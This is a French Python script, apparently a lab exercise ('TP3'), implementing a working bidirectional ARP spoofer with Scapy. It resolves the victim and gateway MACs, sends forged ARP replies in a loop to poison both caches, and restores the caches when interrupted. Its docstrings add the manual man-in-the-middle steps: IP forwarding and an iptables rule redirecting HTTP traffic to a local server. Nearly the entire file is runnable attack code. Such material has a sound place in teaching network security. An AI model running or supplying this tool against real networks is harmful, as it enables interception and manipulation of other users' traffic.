"""
ARP Spoofing et Redirection de Trafic
=============================================
Usage   :
    sudo python3 arp_spoof.py -i <interface> -v <ip_victime> -g <ip_passerelle>

Exemple :
    sudo python3 arp_spoof.py -i eth0 -v 192.168.100.20 -g 192.168.100.1

Étapes complémentaires MANUELLES (cf. README) :
    1. Activer le forwarding IP  : echo 1 > /proc/sys/net/ipv4/ip_forward
    2. Règle iptables PREROUTING : iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
    3. Serveur HTTP minimal      : python3 -m http.server 8080
"""

import argparse
import sys
import signal
import time
from datetime import datetime

try:
    from scapy.all import (
        ARP, Ether, srp, send, get_if_hwaddr, conf
    )
except ImportError:
    print("[ERREUR] Scapy n'est pas installé. pip install scapy")
    sys.exit(1)


# ─────────────────────────────────────────────────────────────
#  RÉSOLUTION MAC PAR ARP REQUEST
# ─────────────────────────────────────────────────────────────
def get_mac(ip: str, interface: str, timeout: int = 3) -> str:
    """
    Envoie un ARP Request sur le segment et retourne l'adresse MAC
    correspondant à l'IP cible.

    ARP Request = op:1, pdst=ip_cible, hwdst=ff:ff:ff:ff:ff:ff (broadcast)
    La cible répond avec son ARP Reply contenant son hwsrc (adresse MAC réelle).
    """
    # Broadcast Ethernet + ARP Request vers l'IP cible
    arp_request = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
    answered, _ = srp(arp_request, iface=interface, timeout=timeout, verbose=False)

    if not answered:
        print(f"[ERREUR] Impossible de résoudre la MAC de {ip}. "
              f"Vérifiez que la machine est active sur le réseau.")
        sys.exit(1)

    mac = answered[0][1].hwsrc
    return mac


# ─────────────────────────────────────────────────────────────
#  ENVOI D'UN ARP REPLY FORGÉ
# ─────────────────────────────────────────────────────────────
def send_arp_poison(target_ip: str, target_mac: str,
                    spoof_ip: str, interface: str):
    """
    Envoie un ARP Reply forgé à target_ip en lui faisant croire
    que spoof_ip correspond à la MAC de notre machine attaquante.

    Champs du paquet ARP Reply forgé :
      op    = 2 (Reply)
      psrc  = spoof_ip    (IP que nous usurpons)
      pdst  = target_ip   (IP de la cible à empoisonner)
      hwsrc = notre MAC   (MAC de la machine attaquante — Scapy l'insère automatiquement)
      hwdst = target_mac  (MAC réelle de la cible)
    """
    arp_reply = ARP(
        op    = 2,
        pdst  = target_ip,
        hwdst = target_mac,
        psrc  = spoof_ip
        # hwsrc est automatiquement l'adresse MAC de l'interface active
    )
    send(arp_reply, iface=interface, verbose=False)


# ─────────────────────────────────────────────────────────────
#  RESTAURATION DU CACHE ARP (étape obligatoire)
# ─────────────────────────────────────────────────────────────
def restore_arp(target_ip: str, target_mac: str,
                source_ip: str, source_mac: str,
                interface: str, count: int = 5):
    """
    Restaure le cache ARP de target_ip en lui renvoyant la vraie
    association IP/MAC de source_ip.

    On envoie le paquet plusieurs fois (count) pour s'assurer
    que le cache est bien mis à jour.
    """
    arp_correct = ARP(
        op    = 2,
        pdst  = target_ip,
        hwdst = target_mac,
        psrc  = source_ip,
        hwsrc = source_mac
    )
    send(arp_correct, iface=interface, verbose=False, count=count)
    print(f"  [RESTORE] Cache ARP de {target_ip} restauré : "
          f"{source_ip} → {source_mac}")


# ─────────────────────────────────────────────────────────────
#  BOUCLE PRINCIPALE D'EMPOISONNEMENT
# ─────────────────────────────────────────────────────────────
def poison_loop(victim_ip: str, victim_mac: str,
                gateway_ip: str, gateway_mac: str,
                interface: str, interval: float = 2.0):
    """
    Envoie en boucle, toutes les `interval` secondes, deux ARP Reply :
      1. À la victime  : "l'IP de la passerelle → c'est MA MAC"
      2. À la passerelle : "l'IP de la victime → c'est MA MAC"

    Les deux caches sont ainsi maintenus empoisonnés de façon continue.
    Si on envoie uniquement à la victime, la passerelle conserve la vraie
    MAC de la victime et le retour du trafic ne passe pas par l'attaquant.
    """
    packets_sent = 0
    attacker_mac = get_if_hwaddr(interface)

    print(f"\n  [INFO] MAC attaquant ({interface}) : {attacker_mac}")
    print(f"  [INFO] Empoisonnement démarré. Intervalle : {interval}s\n")

    while True:
        ts = datetime.now().strftime("%H:%M:%S")

        # Paquet 1 → victime : "passerelle = MA MAC"
        send_arp_poison(victim_ip, victim_mac, gateway_ip, interface)
        print(f"  [{ts}] → VICTIME  {victim_ip:<16} : "
              f"{gateway_ip} est à {attacker_mac} (était {gateway_mac})")

        # Paquet 2 → passerelle : "victime = MA MAC"
        send_arp_poison(gateway_ip, gateway_mac, victim_ip, interface)
        print(f"  [{ts}] → GATEWAY  {gateway_ip:<16} : "
              f"{victim_ip} est à {attacker_mac} (était {victim_mac})")

        packets_sent += 2
        time.sleep(interval)

    return packets_sent


# ─────────────────────────────────────────────────────────────
#  POINT D'ENTRÉE
# ─────────────────────────────────────────────────────────────
def main():
    parser = argparse.ArgumentParser(
        description="ARP Spoofer bidirectionnel avec restauration — TP3",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Exemple :
  sudo python3 arp_spoof.py -i eth0 -v 192.168.100.20 -g 192.168.100.1

Après lancement, activez le forwarding IP sur la machine attaquante :
  echo 1 | sudo tee /proc/sys/net/ipv4/ip_forward

Puis ajoutez la règle iptables de redirection HTTP :
  sudo iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 8080
        """
    )
    parser.add_argument("-i", "--interface", required=True,
                        help="Interface réseau (ex: eth0)")
    parser.add_argument("-v", "--victim", required=True,
                        help="IP de la victime (ex: 192.168.100.20)")
    parser.add_argument("-g", "--gateway", required=True,
                        help="IP de la passerelle (ex: 192.168.100.1)")
    parser.add_argument("--interval", type=float, default=2.0,
                        help="Intervalle entre envois en secondes (défaut: 2)")
    args = parser.parse_args()

    print("=" * 65)
    print("  TP3 — ARP Spoofer bidirectionnel")
    print("=" * 65)
    print(f"  Interface   : {args.interface}")
    print(f"  Victime     : {args.victim}")
    print(f"  Passerelle  : {args.gateway}")
    print(f"  Intervalle  : {args.interval}s")
    print("=" * 65)

    # ── Résolution des adresses MAC réelles ─────────────────
    print("\n[*] Résolution des adresses MAC...")
    victim_mac  = get_mac(args.victim,  args.interface)
    gateway_mac = get_mac(args.gateway, args.interface)
    print(f"  MAC victime      : {victim_mac}")
    print(f"  MAC passerelle   : {gateway_mac}")

    # ── Enregistrement du handler d'interruption ────────────
    def handle_exit(signum, frame):
        print("\n\n[*] Interruption détectée. Restauration des caches ARP...")
        restore_arp(args.victim,  victim_mac,  args.gateway, gateway_mac, args.interface)
        restore_arp(args.gateway, gateway_mac, args.victim,  victim_mac,  args.interface)
        print("[+] Caches ARP restaurés. Arrêt propre.")
        sys.exit(0)

    signal.signal(signal.SIGINT, handle_exit)

    # ── Boucle d'empoisonnement ──────────────────────────────
    print("\n[*] Démarrage de l'empoisonnement ARP. Ctrl+C pour arrêter et restaurer.")
    try:
        poison_loop(
            victim_ip   = args.victim,
            victim_mac  = victim_mac,
            gateway_ip  = args.gateway,
            gateway_mac = gateway_mac,
            interface   = args.interface,
            interval    = args.interval
        )
    except Exception as e:
        print(f"\n[ERREUR] {e}")
        print("[*] Tentative de restauration des caches ARP...")
        restore_arp(args.victim,  victim_mac,  args.gateway, gateway_mac, args.interface)
        restore_arp(args.gateway, gateway_mac, args.victim,  victim_mac,  args.interface)
        sys.exit(1)


if __name__ == "__main__":
    import os
    if os.geteuid() != 0:
        print("[ERREUR] Privilèges root requis. Utilisez sudo.")
        sys.exit(1)
    main()